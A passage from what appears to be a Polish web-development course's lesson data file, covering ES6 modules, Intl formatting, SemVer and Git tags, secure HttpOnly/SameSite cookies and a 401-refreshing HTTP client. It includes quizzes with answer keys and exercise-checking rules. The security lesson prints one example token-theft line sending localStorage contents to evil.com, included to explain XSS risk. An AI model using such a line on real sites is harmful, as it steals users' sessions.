      completionCriteria: ['Zaliczenie ćwiczenia Utility-First', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 4 (JavaScript): 10th lesson — ES6 Modules, Error Handling (try/catch), RegExp & Intl
  4: [
    {
      id: 'js-10',
      moduleId: 4,
      moduleTitle: 'JavaScript — Logika i Interaktywność',
      title: 'Moduły ES6 (import/export), własne klasy Error, RegExp i formatowanie Intl',
      slug: 'moduly-es6-obsługa-bledow-regexp-intl',
      durationMinutes: 45,
      xpReward: 85,
      order: 10,
      summary: 'Jak dzielić kod JavaScript na czyste moduły ES6, tworzyć własne klasy wyjątków (Custom Error), walidować wzorce tekstu za pomocą wyrażeń regularnych (RegExp) i formatować waluty oraz daty przez API Intl.',
      objectives: [
        'Rozróżniać eksport nazwany (named export) od domyślnego (export default)',
        'Rzucać i przechwytywać błędy za pomocą throw new Error() oraz bloku try / catch / finally',
        'Korzystać z wbudowanego obiektu Intl.NumberFormat oraz Intl.DateTimeFormat dla języka polskiego',
      ],
      prerequisites: ['Funkcje i obiekty w JS', 'Asynchroniczność i Fetch API'],
      theoryMarkdown: `W profesjonalnych aplikacjach kod nigdy nie ląduje w jednym gigantycznym pliku liczącym tysiące linii. Dzielimy go na małe, niezależne i łatwe do testowania **Moduły ES6 (ECMAScript Modules)** z wyraźnymi granicami odpowiedzialności.

**1. Eksport nazwany (\`export\`) vs Eksport domyślny (\`export default\`):**
- **Named Export (\`export function formatPLN...\`)**: W jednym pliku możesz wyeksportować wiele funkcji i stałych. Podczas importu musisz użyć dokładnych nazw w nawiasach klamrowych (\`import { formatPLN } from './currency.js'\`), co ułatwia autouzupełnianie i refaktoryzację w całym projekcie oraz pozwala bundlerom na **Tree Shaking** (automatyczne usuwanie nieużywanych funkcji z paczki produkcyjnej).
- **Default Export (\`export default App\`)**: Pozwala na jeden domyślny element z pliku, któremu przy imporcie możesz nadać dowolną nazwę.

**2. Wyrażenia regularne (\`RegExp\`) i natywne formatowanie \`Intl\`:**
Zanim zainstalujesz zewnętrzną bibliotekę do walidacji czy dat, sprawdź wbudowane możliwości języka! \`RegExp\` błyskawicznie weryfikuje wzorce tekstu (np. kod pocztowy \`/^\\d{2}-\\d{3}$/.test(zip)\`), natomiast standardowe API **\`Intl.NumberFormat\`** oraz **\`Intl.DateTimeFormat\`** poprawnie formatują polskie waluty (\`249,99 zł\`) i odmiany dat bez żadnego narzutu zewnętrznych paczek:
\`\`\`js
export function formatPLN(amount) {
  return new Intl.NumberFormat('pl-PL', {
    style: 'currency',
    currency: 'PLN',
  }).format(amount);
}
\`\`\`

**3. Świadoma obsługa wyjątków: \`try / catch / finally\` oraz własne klasy \`Error\`:**
Nigdy nie zostawiaj pustego bloku \`catch (e) {}\`, który cicho ukrywa awarię! Rzucaj opisowe wyjątki (\`throw new Error(...)\`) lub dziedziczone klasy błędów biznesowych, loguj usterkę i wyświetlaj użytkownikowi zrozumiały komunikat. Blok \`finally\` wykonuje się **zawsze** na samym końcu — zarówno po sukcesie, jak i po błędzie — dzięki czemu idealnie nadaje się do wyłączania wskaźnika ładowania (\`isLoading = false\`).`,
      codeExamples: [
        {
          title: 'Własna klasa błędu walidacji i bezpieczny blok try/catch/finally',
          language: 'javascript',
          code: `class ValidationError extends Error {
  constructor(field, message) {
    super(message);
    this.name = 'ValidationError';
    this.field = field;
  }
}

function validateAge(age) {
  if (typeof age !== 'number' || age < 18) {
    throw new ValidationError('age', 'Wymagane ukończone 18 lat.');
  }
  return true;
}`,
          explanation: 'Dziedziczenie po wbudowanej klasie Error pozwala rozróżnić błędy walidacji formularza od awarii sieciowych.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Wydziel funkcje pomocnicze do osobnych plików', description: 'Używaj named exports (export function ...).' },
        { step: 2, title: 'Waliduj dane wejściowe i rzucaj czytelne wyjątki', description: 'Stosuj throw new Error("Konkretny powód").' },
        { step: 3, title: 'Formatuj liczby i daty natywnym API Intl', description: 'Unikaj ciężkich bibliotek zewnętrznych do prostego formatowania walut.' },
      ],
      interactiveExercise: {
        id: 'ex-js-10',
        title: 'Bezpieczny parser i formater ceny z try/catch',
        instructions: 'W zakładce JS napisz blok try { ... } catch (err) { ... }, wywołaj Intl.NumberFormat dla waluty PLN i wypisz sformatowaną kwotę w elemencie #price-out.',
        task: 'Użyj try, catch oraz Intl.NumberFormat w kodzie JavaScript.',
        starterCode: {
          html: '<div id="price-out">Oczekiwanie na przeliczenie...</div>',
          css: '#price-out { font-family: monospace; color: #34d399; font-size: 1.1rem; padding: 12px; background: #0f172a; border-radius: 8px; }',
          js: 'const rawPrice = 249.99;\n// Użyj bloku try / catch oraz Intl.NumberFormat("pl-PL", { style: "currency", currency: "PLN" })\n',
        },
        solutionCode: {
          html: '<div id="price-out">Oczekiwanie na przeliczenie...</div>',
          css: '#price-out { font-family: monospace; color: #34d399; font-size: 1.1rem; padding: 12px; background: #0f172a; border-radius: 8px; }',
          js: 'const rawPrice = 249.99;\ntry {\n  const formatted = new Intl.NumberFormat("pl-PL", { style: "currency", currency: "PLN" }).format(rawPrice);\n  document.getElementById("price-out").textContent = formatted;\n} catch (err) {\n  console.error(err);\n}',
          },
        hints: [
          'Zastosuj blok try { ... } catch (err) { ... }.',
          'Wewnątrz try utwórz new Intl.NumberFormat("pl-PL", { style: "currency", currency: "PLN" }).',
          'Przypisz wynik do document.getElementById("price-out").textContent.',
        ],
        rules: [
          { id: 'r1', description: 'Użyto konstrukcji try / catch', ruleType: 'js_contains', target: 'try' },
          { id: 'r2', description: 'Użyto API Intl.NumberFormat', ruleType: 'js_contains', target: 'Intl.NumberFormat' },
          { id: 'r3', description: 'Element #price-out zawiera sformatowaną kwotę 249,99 zł / PLN', ruleType: 'js_runtime_assert', target: '(() => { const t = __document.getElementById("price-out").textContent; return (t.includes("249,99") || t.includes("249.99")) && (t.includes("zł") || t.includes("PLN")); })()' },
        ],
      },
      independentTask: {
        title: 'Walidator kodu pocztowego PL (RegExp)',
        instructions: 'Napisz funkcję sprawdzającą czy ciąg pasuje do wzorca /^\\d{2}-\\d{3}$/ (np. 00-950).',
        expectedOutcome: 'Funkcja zwraca true dla poprawnych kodów pocztowych i false dla błędnych.',
        starterHint: 'Użyj metody /^[0-9]{2}-[0-9]{3}$/.test(kod).',
      },
      quiz: [
        {
          id: 'q-js10-1',
          question: 'Kiedy wykonuje się kod umieszczony w bloku "finally" konstrukcji try / catch / finally?',
          options: [
            'Zawsze — niezależnie od tego, czy w bloku try wystąpił błąd, czy kod wykonał się poprawnie',
            'Tylko wtedy, gdy w bloku try wystąpił wyjątek',
            'Tylko wtedy, gdy nie było żadnego błędu',
            'Wyłącznie podczas pracy w Node.js',
          ],
          correctAnswer: 0,
          explanation: 'Blok finally gwarantuje wykonanie operacji porządkowych (np. zamknięcie połączenia lub wyłączenie stanu ładowania).',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Pusty blok catch (połykanie błędów — silent failure)',
          whyItHappens: 'Chęć szybkiego pozbycia się czerwonego komunikatu w konsoli.',
          howToFix: 'Zawsze loguj błąd lub wyświetl czytelny komunikat dla użytkownika w interfejsie.',
          badCode: 'try { saveData(); } catch (e) {}',
          goodCode: 'try { saveData(); } catch (e) { console.error(e); showErrorToast("Nie udało się zapisać danych."); }',
        },
      ],
      practicalTask: {
        title: 'Moduł walidacji i formatowania danych zamówienia',
        brief: 'Stwórz moduł ES6 eksportujący funkcje walidacji e-maila oraz formatowania kwot w PLN.',
        steps: ['Zdefiniuj funkcję z RegExp', 'Dodaj formatowanie Intl.NumberFormat', 'Obsłuż błędy w try/catch'],
        deliverable: 'Czysty moduł narzędziowy gotowy do testów jednostkowych.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z try/catch i Intl', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 5 (Git & GitHub): 6th lesson — SemVer, Git Tags, Releases & Git Hooks (Husky)
  5: [
    {
      id: 'git-6',
      moduleId: 5,
      moduleTitle: 'Git i GitHub — Kontrola Wersji i Zespołowa Praca',
      title: 'Wydania produkcyjne: Wersjonowanie SemVer (v1.0.0), Git Tags, Releases i Git Hooks',
      slug: 'git-tags-semver-releases-git-hooks',
      durationMinutes: 35,
      xpReward: 70,
      order: 6,
      summary: 'Jak profesjonalnie oznaczać stabilne wydania produkcyjne za pomocą tagów Gita (git tag -a), stosować semantyczne wersjonowanie SemVer (MAJOR.MINOR.PATCH) oraz blokować błędne commity przez Git Hooks.',
      objectives: [
        'Stosować standard Semantic Versioning (MAJOR.MINOR.PATCH) w projektach komercyjnych',
        'Tworzyć opisane tagi wydań (annotated tags) i wypychać je na GitHub (git push origin --tags)',
        'Konfigurować hook pre-commit (Husky + lint-staged) uruchamiający testy przed każdym commitem',
      ],
      prerequisites: ['Gałęzie i Pull Requesty', 'Kultura Code Review i rebase'],
      theoryMarkdown: `Gdy aplikacja działa już na produkcji, zespół musi dokładnie wiedzieć, jaka wersja kodu kryje się za zgłoszonym błędem, jak bezpiecznie oznaczać kolejne wydania i w jaki sposób automatycznie zatrzymać zepsuty kod jeszcze zanim trafi do repozytorium. Do tego służą **Semantic Versioning (SemVer)**, **Tagi Gita** oraz **Git Hooks**.

**1. Standard SemVer (\`MAJOR.MINOR.PATCH\`, np. \`v2.4.1\`):**
Każdy numer wersji ma ścisłe znaczenie kontraktowe dla innych programistów i systemów:
- **MAJOR (\`2.x.x\`)** — zmiany zrywające zgodność wsteczną (*breaking changes*), np. usunięcie starego endpointu API lub zmiana formatu odpowiedzi.
- **MINOR (\`x.4.x\`)** — nowe funkcjonalności dodane w sposób całkowicie kompatybilny wstecz.
- **PATCH (\`x.x.1\`)** — drobne poprawki błędów (*bugfixes*) i łaty bezpieczeństwa bez zmiany publicznego interfejsu.

**2. Tagi Gita (\`git tag\`) i publikacja GitHub Releases:**
W przeciwieństwie do gałęzi (które cały czas przesuwają się do przodu z każdym nowym commitem), tag jest trwałą etykietą przypiętą do konkretnego, historycznego commita wydania. Zawsze używaj opisanych tagów z flagą \`-a\` (*annotated tag*) i pamiętaj, że zwykłe \`git push\` nie wysyła tagów automatycznie — trzeba je wypchnąć jawnie:
\`\`\`bash
git tag -a v1.2.0 -m "Release v1.2.0: Logowanie i panel kursanta"
git push origin v1.2.0
\`\`\`

**3. Git Hooks (Husky + lint-staged) — automatyczna straż jakości:**
Aby żaden z programistów przypadkiem nie wysłał kodu z błędem składni, nieużywanym importem ani zepsutym formatowaniem, podpinamy skrypt **\`pre-commit\`** lub **\`pre-push\`**. Narzędzia takie jak Husky uruchamiają automatycznie \`tsc --noEmit\`, ESLint i testy jednostkowe na zmienionych plikach — jeśli test nie przejdzie, Git blokuje commit zanim usterka trafi do wspólnej historii!`,
      codeExamples: [
        {
          title: 'Konfiguracja pre-commit hooka w package.json (Husky + lint-staged)',
          language: 'json',
          code: `{
  "scripts": {
    "prepare": "husky",
    "precommit:check": "tsc --noEmit && npm test"
  },
  "lint-staged": {
    "*.{ts,tsx}": ["eslint --fix", "prettier --write"]
  }
}`,
          explanation: 'Hook pre-commit automatycznie sprawdza typy TypeScript i formatowanie zanim Git pozwoli zapisać commit.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Sprawdź stan gałęzi main', description: 'Upewnij się, że wszystkie testy przechodzą.' },
        { step: 2, title: 'Utwórz tag z adnotacją', description: 'Wykonaj git tag -a v1.0.0 -m "Pierwsze wydanie produkcyjne".' },
        { step: 3, title: 'Opublikuj GitHub Release', description: 'Wypchnij tag na serwer i wygeneruj Changelog.' },
      ],
      interactiveExercise: {
        id: 'ex-git-6',
        title: 'Karta wydania produkcyjnego SemVer',
        instructions: 'Zbuduj w HTML kartę wydania zawierającą wersję <code>v1.2.0</code>, komendę <code>git tag -a v1.2.0</code> oraz opis "Stabilne wydanie produkcyjne".',
        task: 'Umieść znacznik wersji v1.2.0 oraz komendę git tag -a w kodzie HTML.',
        starterCode: {
          html: '<div class="release-box">\n  <!-- Dodaj wersję v1.2.0 oraz komendę git tag -a -->\n</div>',
          css: '.release-box { background: #0f172a; border: 1px solid #334155; padding: 16px; border-radius: 12px; color: #f8fafc; font-family: sans-serif; }\ncode { color: #38bdf8; font-family: monospace; }',
          js: 'console.log("Rejestr wydań SemVer gotowy.");',
        },
        solutionCode: {
          html: '<div class="release-box">\n  <h3>Wydanie <code>v1.2.0</code> — Stabilne wydanie produkcyjne</h3>\n  <p>Komenda: <code>git tag -a v1.2.0</code></p>\n</div>',
          css: '.release-box { background: #0f172a; border: 1px solid #334155; padding: 16px; border-radius: 12px; color: #f8fafc; font-family: sans-serif; }\ncode { color: #38bdf8; font-family: monospace; }',
          js: 'console.log("Rejestr wydań SemVer gotowy.");',
        },
        hints: [
          'Wpisz w HTML tekst v1.2.0.',
          'Wpisz komendę git tag -a.',
          'Dodaj tekst Stabilne wydanie produkcyjne.',
        ],
        rules: [
          { id: 'r1', description: 'Wersja v1.2.0 obecna w HTML', ruleType: 'html_contains', target: 'v1.2.0' },
          { id: 'r2', description: 'Komenda git tag -a obecna w HTML', ruleType: 'html_contains', target: 'git tag -a' },
          { id: 'r3', description: 'Opis Stabilne wydanie produkcyjne obecny', ruleType: 'html_contains', target: 'Stabilne wydanie produkcyjne' },
        ],
      },
      independentTask: {
        title: 'Automatyczny Changelog z Conventional Commits',
        instructions: 'Pogrupuj listę commitów zaczynających się od feat: oraz fix: w czytelną notatkę wydania v1.1.0.',
        expectedOutcome: 'Przejrzysta lista nowości i naprawionych błędów dla zespołu i użytkowników.',
        starterHint: 'Użyj git log --oneline v1.0.0..HEAD.',
      },
      quiz: [
        {
          id: 'q-git6-1',
          question: 'Którą część numeru wersji SemVer (MAJOR.MINOR.PATCH) należy zwiększyć, gdy naprawiamy błąd bezpieczeństwa bez zmiany API?',
          options: [
            'PATCH (np. z 1.4.2 na 1.4.3)',
            'MAJOR (np. z 1.4.2 na 2.0.0)',
            'MINOR (np. z 1.4.2 na 1.5.0)',
            'Żadną — nadpisujemy stary tag',
          ],
          correctAnswer: 0,
          explanation: 'Poprawki błędów kompatybilne wstecz zwiększają trzeci człon wersji (PATCH).',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Zapominanie o wypchnięciu tagów (zwykłe git push nie wysyła tagów)',
          whyItHappens: 'Domyślnie git push przesyła tylko commity z bieżącej gałęzi.',
          howToFix: 'Używaj jawnego git push origin v1.2.0 lub git push origin --tags.',
          badCode: 'git tag -a v1.2.0 -m "release" && git push',
          goodCode: 'git tag -a v1.2.0 -m "release" && git push origin v1.2.0',
        },
      ],
      practicalTask: {
        title: 'Konfiguracja wydania v1.0.0',
        brief: 'Oznacz stabilny punkt historii projektu tagiem z adnotacją.',
        steps: ['Zweryfikuj git status', 'Wykonaj git tag -a v1.0.0 -m "Init release"', 'Sprawdź listę tagów poleceniem git tag -n'],
        deliverable: 'Oznaczona wersja wydania w repozytorium.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia SemVer', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 10 (Security): 5th lesson — Secure Cookies (HttpOnly, Secure, SameSite) & Session Architecture
  10: [
    {
      id: 'sec-5',
      moduleId: 10,
      moduleTitle: 'Autoryzacja i Bezpieczeństwo Aplikacji',
      title: 'Bezpieczne Ciasteczka (HttpOnly, Secure, SameSite) i Architektura Sesji vs JWT',
      slug: 'bezpieczne-ciasteczka-httponly-samesite-sesje',
      durationMinutes: 45,
      xpReward: 90,
      order: 5,
      summary: 'Gdzie bezpiecznie przechowywać tokeny sesyjne w przeglądarce: dlaczego localStorage jest podatny na atak XSS, jak skonfigurować flagi ciasteczek HttpOnly, Secure i SameSite=Strict oraz jak unieważniać skompromitowane sesje.',
      objectives: [
        'Skonfigurować ciasteczka autoryzacyjne odporne na odczyt przez złośliwy skrypt JavaScript (HttpOnly)',
        'Dobierać politykę SameSite (Strict, Lax, None) dla ochrony przed atakami CSRF',
        'Wdrożyć rotację Refresh Tokenów oraz czarną listę unieważnionych sesji (Token Revocation)',
      ],
      prerequisites: ['Haszowanie bcrypt i JWT', 'Ochrona przed OWASP Top 10'],
      theoryMarkdown: `Jednym z najczęstszych pytań na technicznych rozmowach rekrutacyjnych jest: *„Gdzie po stronie przeglądarki przechowujesz token sesyjny albo JWT i dlaczego?”*. Od Twojej odpowiedzi zależy, czy aplikacja będzie odporna na najpopularniejsze ataki internetowe z listy OWASP Top 10.

**1. Dlaczego \`localStorage\` bywa niebezpieczny?**
Wszystko, co zapiszesz w \`window.localStorage\` lub \`sessionStorage\`, jest dostępne dla **każdego** skryptu JavaScript działającego w obrębie Twojej domeny. Jeśli w formularzu komentarza lub w zewnętrznym skrypcie pojawi się podatność **XSS** (*Cross-Site Scripting*), atakujący jedną linijką \`fetch('https://evil.com?t=' + localStorage.getItem('token'))\` może wykraść sesję użytkownika.

**2. Złoty standard produkcyjny: Ciasteczka z flagami bezpieczeństwa:**
Zamiast przekazywać token w JSON-ie do \`localStorage\`, backend ustawia go bezpośrednio w odpowiedzi HTTP poprzez nagłówek \`Set-Cookie\` z trzema kluczowymi flagami ochronnymi:
\`\`\`ts
res.cookie('access_token', signedJwt, {
  httpOnly: true,     // Niewidoczne dla document.cookie w JS (ochrona przed XSS!)
  secure: true,       // Wysyłane wyłącznie przez szyfrowany protokół HTTPS
  sameSite: 'strict', // Blokuje wysyłanie ciasteczka z obcych stron (ochrona CSRF!)
  maxAge: 15 * 60 * 1000, // Krótki czas życia: 15 minut
  path: '/',
});
\`\`\`
Po stronie Reacta pamiętaj o przekazaniu opcji \`credentials: 'include'\` w \`fetch()\` (oraz \`credentials: true\` w konfiguracji CORS serwera), inaczej przeglądarka nie dołączy ciasteczek do zapytań między subdomenami.

**3. Architektura Sesji serwerowych vs Bezstanowe JWT:**
Klasyczna sesja z identyfikatorem w **Redisie** daje natychmiastową możliwość wylogowania dowolnego urządzenia w ułamku sekundy. Z kolei w architekturze z JWT łączymy krótkotrwały Access Token (15 min) z długotrwałym **Refresh Tokenem** zapisanym w bazie — dzięki temu w razie kradzieży lub zmiany hasła możemy unieważnić sesję (*Token Revocation*) przy kolejnym odświeżeniu.`,
      codeExamples: [
        {
          title: 'Bezpieczne ustawienie i wyczyszczenie ciasteczka sesyjnego w Express.js',
          language: 'typescript',
          code: `app.post('/api/auth/logout', (req, res) => {
  res.clearCookie('access_token', {
    httpOnly: true,
    secure: true,
    sameSite: 'strict',
  });
  return res.status(200).json({ message: 'Sesja została bezpiecznie zakończona.' });
});`,
          explanation: 'Podczas wylogowania serwer nadpisuje ciasteczko HttpOnly z natychmiastową datą wygaśnięcia.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Włącz flagę HttpOnly', description: 'Zablokuj dostęp do tokenu przez document.cookie.' },
        { step: 2, title: 'Wymuś HTTPS flagą Secure', description: 'Zapobiegnij podsłuchaniu ciasteczka w sieci Wi-Fi (Man-in-the-Middle).' },
        { step: 3, title: 'Skonfiguruj SameSite', description: 'Użyj Lax lub Strict, aby zablokować nieautoryzowane żądania Cross-Site.' },
      ],
      interactiveExercise: {
        id: 'ex-sec-5',
        title: 'Konfigurator nagłówka Set-Cookie w Express',
        instructions: 'W zakładce JS uzupełnij obiekt konfiguracji ciasteczka o właściwości httpOnly: true, secure: true oraz sameSite: "strict".',
        task: 'Skonfiguruj flagi bezpieczeństwa httpOnly, secure i sameSite.',
        starterCode: {
          html: '<div class="cookie-audit">Audyt polityki ciasteczek sesyjnych</div>',
          css: '.cookie-audit { padding: 14px; background: #0f172a; border: 1px solid #10b981; color: #d1fae5; border-radius: 10px; font-family: monospace; }',
          js: 'const cookieOptions = {\n  // Uzupełnij flagi httpOnly: true, secure: true, sameSite: "strict"\n};\nconsole.log(cookieOptions);',
        },
        solutionCode: {
          html: '<div class="cookie-audit">Audyt polityki ciasteczek sesyjnych</div>',
          css: '.cookie-audit { padding: 14px; background: #0f172a; border: 1px solid #10b981; color: #d1fae5; border-radius: 10px; font-family: monospace; }',
          js: 'const cookieOptions = {\n  httpOnly: true,\n  secure: true,\n  sameSite: "strict"\n};\nconsole.log(cookieOptions);',
        },
        hints: [
          'Dodaj właściwość httpOnly: true.',
          'Dodaj właściwość secure: true.',
          'Dodaj właściwość sameSite: "strict".',
        ],
        rules: [
          { id: 'r1', description: 'Obiekt cookieOptions ma httpOnly ustawione na boolean true', ruleType: 'js_runtime_assert', target: 'cookieOptions && cookieOptions.httpOnly === true' },
          { id: 'r2', description: 'Obiekt cookieOptions ma secure ustawione na boolean true', ruleType: 'js_runtime_assert', target: 'cookieOptions && cookieOptions.secure === true' },
          { id: 'r3', description: 'Polityka sameSite ustawiona na "strict" (lub "lax")', ruleType: 'js_runtime_assert', target: 'cookieOptions && (cookieOptions.sameSite === "strict" || cookieOptions.sameSite === "lax")' },
        ],
      },
      independentTask: {
        title: 'Mechanizm Refresh Token Rotation',
        instructions: 'Zaprojektuj endpoint /api/auth/refresh, który przy każdym odświeżeniu unieważnia poprzedni Refresh Token i wydaje nową parę.',
        expectedOutcome: 'Natychmiastowe wykrycie próby ponownego użycia skradzionego tokenu.',
        starterHint: 'Zapisuj identyfikator jti tokenu w bazie danych lub Redisie.',
      },
      quiz: [
        {
          id: 'q-sec5-1',
          question: 'Przed jakim atakiem chroni przede wszystkim flaga "HttpOnly" ustawiona na ciasteczku sesyjnym?',
          options: [
            'Przed kradzieżą tokenu sesyjnego przez złośliwy kod JavaScript wstrzyknięty w ataku XSS (Cross-Site Scripting)',
            'Przed atakiem SQL Injection w bazie PostgreSQL',
            'Przed przeciążeniem serwera DDoS',
            'Przed błędami typowania w TypeScript',
          ],
          correctAnswer: 0,
          explanation: 'Ciasteczko z flagą HttpOnly jest całkowicie niewidoczne dla obiektu document.cookie w JavaScript.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Pomijanie credentials: "include" w zapytaniach fetch() po stronie Reacta',
          whyItHappens: 'Domyślnie przeglądarka nie dołącza ciasteczek do zapytań cross-origin.',
          howToFix: 'Ustaw credentials: "include" w fetch() oraz credentials: true w konfiguracji middleware CORS na backendzie.',
          badCode: 'fetch("https://api.domena.pl/profile")',
          goodCode: 'fetch("https://api.domena.pl/profile", { credentials: "include" })',
        },
      ],
      practicalTask: {
        title: 'Wdrożenie bezpiecznych ciasteczek sesyjnych',
        brief: 'Przenieś token autoryzacyjny z localStorage do ciasteczka HttpOnly.',
        steps: ['Zainstaluj cookie-parser w Express', 'Ustaw res.cookie z flagami HttpOnly i Secure', 'Skonfiguruj odczyt ciasteczka w middleware autoryzacji'],
        deliverable: 'Bezpieczna obsługa sesji odporna na wyciek przez XSS.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z flagami ciasteczek', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 11 (Full Stack Integration): 4th and 5th lessons
  11: [
    {
      id: 'fullstack-4',
      moduleId: 11,
      moduleTitle: 'Full Stack — Integracja Całego Ekosystemu',
      title: 'Klient HTTP, Interceptory autoryzacji, automatyczny Refresh Token i CORS',
      slug: 'klient-http-interceptory-refresh-token-cors',
      durationMinutes: 45,
      xpReward: 90,
      order: 4,
      summary: 'Jak zbudować niezawodną warstwę komunikacji HTTP na linii React–Express: centralny klient API, automatyczne dołączanie nagłówka Authorization Bearer oraz bezszwowe odświeżanie wygasłego tokenu (401 Retry Queue).',
      objectives: [
        'Stworzyć centralny wrapper wokół Fetch API / Axios z obsługą bazowego adresu API i timeoutów',
        'Zaimplementować wzorzec Request & Response Interceptor dla automatycznego odświeżania sesji po błędzie 401',
        'Prawidłowo skonfigurować nagłówki CORS (Access-Control-Allow-Origin, Allow-Credentials) między klientem a serwerem',
      ],
      prerequisites: ['TanStack Query', 'Tokeny JWT i Refresh Token'],
      theoryMarkdown: `W profesjonalnej aplikacji React żaden komponent UI nie powinien wywoływać bezpośrednio surowego \`fetch('http://localhost:4000/api/...')\` z ręcznie doklejonymi nagłówkami \`Authorization\`, powtarzaną obsługą błędów HTTP czy sprawdzaniem statusów. Zamiast duplikować ten kod w dziesiątkach plików, budujemy jeden **centralny klient HTTP (API Client)**, który stanowi jedyny punkt komunikacji frontendu z backendem.

**1. Korzyści z centralnej warstwy komunikacji (Wrapper + Interceptors):**
- **Jedna konfiguracja bazowego URL i nagłówków:** Adres backendu pobieramy ze zmiennej \`import.meta.env.VITE_API_URL\`, dodajemy domyślnie \`Content-Type: application/json\` oraz \`credentials: 'include'\` dla ciasteczek sesyjnych.
- **Spójne parsowanie błędów:** Gdy API zwróci kod \`4xx\` lub \`5xx\`, klient odczytuje ustrukturyzowany komunikat błędu z serwera i rzuca czytelny wyjątek obsługiwany jednolicie przez TanStack Query i toasty powiadomień.

**2. Jak działa Response Interceptor przy wygaśnięciu Access Tokenu (401 Retry)?**
Krótkotrwałe tokeny dostępowe (ważne np. 15 minut) drastycznie zwiększają bezpieczeństwo, ale nie powinny co chwilę wyrzucać użytkownika do ekranu logowania:
1. Komponent wysyła żądanie \`GET /api/orders\`.
2. Serwer zwraca \`401 Unauthorized\`, ponieważ Access Token właśnie wygasł.
3. Interceptor przechwytuje \`401\`, po cichu wysyła żądanie odświeżenia sesji \`POST /api/auth/refresh\` i po otrzymaniu nowego tokena **automatycznie ponawia** oryginalne żądanie \`GET /api/orders\`.
4. **Ochrona przed pętlą i wyścigiem (*Mutex*):** Jeśli sam endpoint \`/api/auth/refresh\` zwróci 401 (Refresh Token również wygasł), **nie wolno** ponawiać próby w nieskończoność — wtedy czyścimy sesję i prosimy o ponowne zalogowanie. Gdy 5 zapytań wygaśnie w tej samej milisekundzie, dzielą one jedną wspólną obietnicę \`refreshPromise\`, wysyłając do serwera tylko jedno odświeżenie.

**3. Polityka CORS na produkcji:**
Pamiętaj, że przy włączonym \`credentials: 'include'\` serwer w nagłówku \`Access-Control-Allow-Origin\` nie może zwracać gwiazdki \`*\`, lecz musi wskazać dokładny adres frontendu.`,
      codeExamples: [
        {
          title: 'Centralny klient Fetch z automatycznym odświeżaniem tokenu przy statusie 401',
          language: 'typescript',
          code: `export async function apiFetch(endpoint: string, options: RequestInit = {}) {
  const res = await fetch(\`/api\${endpoint}\`, {
    ...options,
    credentials: 'include',
    headers: { 'Content-Type': 'application/json', ...options.headers },
  });

  if (res.status === 401) {
    const refreshRes = await fetch('/api/auth/refresh', { method: 'POST', credentials: 'include' });
    if (refreshRes.ok) {
      return fetch(\`/api\${endpoint}\`, { ...options, credentials: 'include' });
    }
  }
  return res;
}`,
          explanation: 'Wszystkie komponenty korzystają z jednej funkcji apiFetch, dzięki czemu obsługa sesji i błędów jest w jednym miejscu.',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Utwórz plik src/api/client.ts', description: 'Skonfiguruj bazowy URL ze zmiennej środowiskowej VITE_API_URL.' },
        { step: 2, title: 'Dodaj obsługę nagłówków i credentials', description: 'Zapewnij przekazywanie tokenów w każdym żądaniu.' },
        { step: 3, title: 'Obsłuż kod 401 Unauthorized', description: 'Wywołaj odświeżenie sesji lub przekieruj do logowania.' },
      ],
      interactiveExercise: {
        id: 'ex-fs-4',
        title: 'Interceptor klienta HTTP w JavaScript',
        instructions: 'W zakładce JS dokończ funkcję apiClient: ustaw nagłówek Authorization z wartością "Bearer " + token oraz sprawdź warunek status === 401.',
        task: 'Dodaj nagłówek Bearer oraz sprawdzenie status === 401 w kodzie JS.',
        starterCode: {
          html: '<div class="api-status">Klient HTTP z obsługą 401 Retry</div>',
          css: '.api-status { padding: 14px; background: #0f172a; border: 1px solid #38bdf8; color: #e0f2fe; border-radius: 10px; font-family: monospace; }',
          js: 'function createHeaders(token, status) {\n  // Ustaw Authorization: "Bearer " + token i sprawdź status === 401\n}',
        },
        solutionCode: {
          html: '<div class="api-status">Klient HTTP z obsługą 401 Retry</div>',
          css: '.api-status { padding: 14px; background: #0f172a; border: 1px solid #38bdf8; color: #e0f2fe; border-radius: 10px; font-family: monospace; }',
          js: 'function createHeaders(token, status) {\n  const headers = { Authorization: "Bearer " + token };\n  if (status === 401) {\n    return { refreshRequired: true, headers };\n  }\n  return headers;\n}',
        },
        hints: [
          'Użyj ciągu "Bearer " w nagłówku Authorization.',
          'Sprawdź warunek status === 401.',
        ],
        rules: [
          { id: 'r1', description: 'Użyto prefiksu Bearer', ruleType: 'js_contains', target: 'Bearer' },
          { id: 'r2', description: 'Sprawdzono kod odpowiedzi 401', ruleType: 'js_contains', target: '401' },
        ],
      },
      independentTask: {
        title: 'Kolejka oczekujących zapytań podczas Refreshu (Mutex)',
        instructions: 'Zabezpiecz interceptor tak, aby 5 równoczesnych zapytań zwracających 401 wywołało tylko jedno żądanie /api/auth/refresh.',
        expectedOutcome: 'Brak wyścigu (race condition) przy odświeżaniu tokenów.',
        starterHint: 'Przechowuj obietnicę refreshPromise w zmiennej modułowej.',
      },
      quiz: [
        {
          id: 'q-fs4-1',
          question: 'Po co w kliencie HTTP stosuje się wzorzec Response Interceptor dla kodu 401?',
          options: [
            'Aby automatycznie odświeżyć wygasły Access Token w tle i ponowić zapytanie bez przerywania pracy użytkownika',
            'Aby przyspieszyć renderowanie CSS',
            'Aby zastąpić bazę danych PostgreSQL',
            'Aby ominąć walidację formularzy',
          ],
          correctAnswer: 0,
          explanation: 'Interceptor 401 pozwala utrzymać krótki czas życia Access Tokenu (np. 15 min) przy zachowaniu płynnego UX.',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Nieskończona pętla odświeżania, gdy sam endpoint /api/auth/refresh zwróci 401',
          whyItHappens: 'Interceptor próbuje odświeżyć token również dla nieudanego zapytania odświeżającego.',
          howToFix: 'Dodaj flagę _retry = true lub wyklucz ścieżkę /api/auth/refresh z interceptora.',
          badCode: 'if (res.status === 401) return refreshAndRetry(req); // pętla dla /auth/refresh!',
